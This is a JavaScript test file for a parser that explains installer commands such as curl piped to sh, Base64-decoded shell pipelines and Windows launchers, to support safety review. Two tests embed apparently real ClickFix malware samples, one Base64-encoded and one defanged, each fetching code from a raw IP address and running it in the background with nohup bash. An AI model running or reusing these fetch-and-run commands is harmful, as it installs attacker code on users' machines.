import test from 'node:test'
import assert from 'node:assert/strict'
import { parseInstallerCommand as parse } from '../src/installer-command.js'

test('explains a literal curl to shell pipeline', () => {
  const result = parse("curl -f -sSL 'https://example.invalid/install.sh'|sh")
  assert.equal(result.url, 'https://example.invalid/install.sh')
  assert.equal(result.followRedirects, true)
  assert.equal(result.immediateShell, true)
  assert.equal(result.supported, true)
})

test('rejects extra options, interpolation, extra commands and curl globbing with positions', () => {
  for (const suffix of ['-O https://example.invalid', '"https://example.invalid/$x"', 'https://e.invalid | sh; echo more', "'https://e.invalid/{a,b}'"]) {
    const result = parse('curl ' + suffix + ' | sh')
    assert.equal(result.supported, false)
    assert.ok(result.diagnostic && result.diagnostic.end > result.diagnostic.start)
    assert.equal(result.url, null)
  }
})

test('captures the literal Homebrew download before Bash would run its output', () => {
  const url = 'https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh'
  const source = '/bin/bash -c "$(curl -fsSL ' + url + ')"'
  const result = parse(source)
  assert.equal(result.supported, true)
  assert.equal(result.url, url)
  assert.equal(result.source, source)
  assert.equal(result.followRedirects, true)
  assert.equal(result.immediateShell, false)
})

test('requires the whole quoted substitution to contain only one supported curl', () => {
  const prefix = '/bin/bash -c "$(curl '
  for (const tail of ['-O https://example.invalid)"', 'https://example.invalid | sh)"',
    'https://example.invalid)" extra', 'https://example.invalid); echo more"',
    'https://example.invalid/$(uname))"']) {
    const result = parse(prefix + tail)
    assert.equal(result.supported, false)
    assert.equal(result.url, null)
    assert.ok(result.diagnostic)
  }
  const badFlag = parse(prefix + '-O https://example.invalid)"')
  assert.equal(badFlag.source.slice(badFlag.diagnostic!.start, badFlag.diagnostic!.end), '-O')
})

test('inspects the supplied ClickFix sample without offering its destination for download', () => {
  const sample = 'Y3VybCAtcyBodHRwOi8vNDUuMTQ2LjEzMC4xMzIvZC9yb2JlcnRvNjAxMzUgfCBub2h1cCBiYXNoICY='
  const report = parse('echo "' + sample + '" | base64 -d | bash')
  assert.equal(report.supported, true)
  assert.equal(report.url, null)
  assert.equal(report.encodedShell?.shell, 'bash')
  assert.match(report.encodedShell?.text ?? '', /^curl -s http:/)
  assert.match(report.encodedShell?.findings.join(' ') ?? '', /segundo plano/)
})

test('decodes literal shell input only and keeps arbitrary decoded text inert', () => {
  const body = Buffer.from('echo "curl | nohup bash &"').toString('base64')
  const cmd = "echo '" + body + "' | base64 --decode | /bin/sh"
  assert.deepEqual(parse(cmd).encodedShell?.findings, [])
  for (const input of [cmd + '; other', cmd.replace(body, '$variable'), cmd.replace(body, '/w=='), cmd.replace(body,'aaaa=')]) {
    assert.equal(parse(input).supported, false)
  }
})

test('explains a quoted plaintext argument supplied to the Base64 decoder', () => {
  const literal = 'curl -s hxxp\\://45.146.130.131/d/vipx14350 | nohup bash &'
  const command = 'echo "' + literal + '" | base64 -d | bash'
  const report = parse(command)
  assert.equal(report.url, null)
  assert.equal(report.encodedShell, undefined)
  assert.match(report.diagnostic?.message ?? '', /Base64 inválido/)
  assert.equal(command.slice(report.diagnostic!.start, report.diagnostic!.end), literal)
})

test('distinguishes streaming, printing and decoding the same pipe', () => {
  for (const shell of ['sh', 'bash', '/bin/bash']) {
    const text = 'curl https://example.invalid/sample | ' + shell
    const direct = parse(text)
    assert.equal(direct.shell, shell)
    assert.equal(direct.url, 'https://example.invalid/sample')
    for (const quote of ["'", '"']) {
      const printed = parse('echo ' + quote + text + quote)
      assert.equal(printed.literalOutput, text)
      assert.equal(printed.url, null)
    }
    const encoded = parse('echo "' + Buffer.from(text).toString('base64') + '" | base64 -d | sh')
    assert.equal(encoded.url, null)
    assert.equal(encoded.encodedShell?.text, text)
    assert.ok(encoded.encodedShell?.findings.some(f => f.includes(shell)))
  }
  assert.equal(parse('echo "$variable"').literalOutput, undefined)
  assert.equal(parse('curl https://example.invalid | bash; extra').supported, false)
})

test('identifies Windows entry points and preserves the visible arguments for review', () => {
  for (const [source, program, mode] of [
    ['PowerShell.EXE -NoProfile -Command "Write-Output Yopo"', 'PowerShell', 'command'],
    ['pwsh -File demo.ps1', 'PowerShell', 'file'],
    ['cmd.exe /c echo Yopo', 'cmd.exe', 'command'],
    ['CMD /K echo Yopo', 'cmd.exe', 'interactive'],
    ['mshta.exe', 'mshta.exe', 'missing'],
    ['mshta.exe https://example.invalid/demo.hta', 'mshta.exe', 'resource'],
    ['mshta.exe %DOCUMENT%', 'mshta.exe', 'partial'],
    ['powershell -Unknown example', 'PowerShell', 'partial'],
  ]) {
    const report = parse(source)
    assert.equal(report.windows?.program, program)
    assert.equal(report.windows?.mode, mode)
    assert.equal(report.url, null)
  }
  assert.equal(parse('echo "cmd.exe /c echo Yopo"').windows, undefined)
  assert.equal(parse('mshta.exe.backup example').windows, undefined)
})

test('attributes nohup to each pipeline process independently of a final ampersand', () => {
  const url = 'https://example.invalid/sample'
  for (const left of ['', 'nohup ']) {
    for (const right of ['', 'nohup ']) {
      for (const end of ['', '&']) {
        const text = left + 'curl -s ' + url + ' | ' + right + 'bash' + end
        const report = parse(text)
        assert.equal(report.url, url)
        const messages = report.executionNotes?.join(' ') ?? ''
        assert.equal(messages.includes('curl ignoraria'), Boolean(left))
        assert.equal(messages.includes('bash ignoraria'), Boolean(right))
        assert.equal(messages.includes('segundo plano'), Boolean(end))
      }
    }
  }
  for (const suffix of ['nohup', 'nohup nohup bash', 'nohup bash && outro', 'nohup bash & outro', 'nohup bash "&"']) {
    assert.equal(parse('curl ' + url + ' | ' + suffix).supported, false)
  }
  assert.equal(parse('echo "nohup bash &"').executionNotes, undefined)
})

test('points to both operators when a pipe follows a background terminator', () => {
  for (const pair of ['& |', '&|', '&  |']) {
    const source = 'curl -s https://example.invalid/sample | nohup bash ' + pair + ' base64 -d | bash'
    const result = parse(source)
    assert.equal(result.supported, false)
    assert.equal(result.url, null)
    assert.match(result.diagnostic!.message, /segundo plano/)
    assert.equal(source.slice(result.diagnostic!.start, result.diagnostic!.end), pair)
  }
})

test('reads an unquoted escaped scheme colon while preserving diagnostic positions', () => {
  const address = String.raw`http\://example.invalid/sample`
  const source = 'curl -s ' + address + ' | nohup bash & | base64 -d | bash'
  const report = parse(source)
  assert.equal(report.url, null)
  assert.equal(source.slice(report.diagnostic!.start, report.diagnostic!.end), '& |')
  assert.equal(parse('curl ' + address + ' | sh').url, 'http://example.invalid/sample')
  assert.equal(parse('curl "' + address + '" | sh').supported, false)
})

test('recognizes the official rustup command with its transport restrictions', () => {
  const command = "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh"
  const report = parse(command)
  assert.equal(report.url, 'https://sh.rustup.rs')
  assert.equal(report.shell, 'sh')
  assert.equal(report.followRedirects, false)
  assert.deepEqual(report.transport, {httpsOnly:true, minVersion:'TLSv1.2'})
  for (const replacement of ['=http', '=https,http', '$protocol', '']) {
    assert.equal(parse(command.replace('=https',replacement)).supported, false)
  }
})
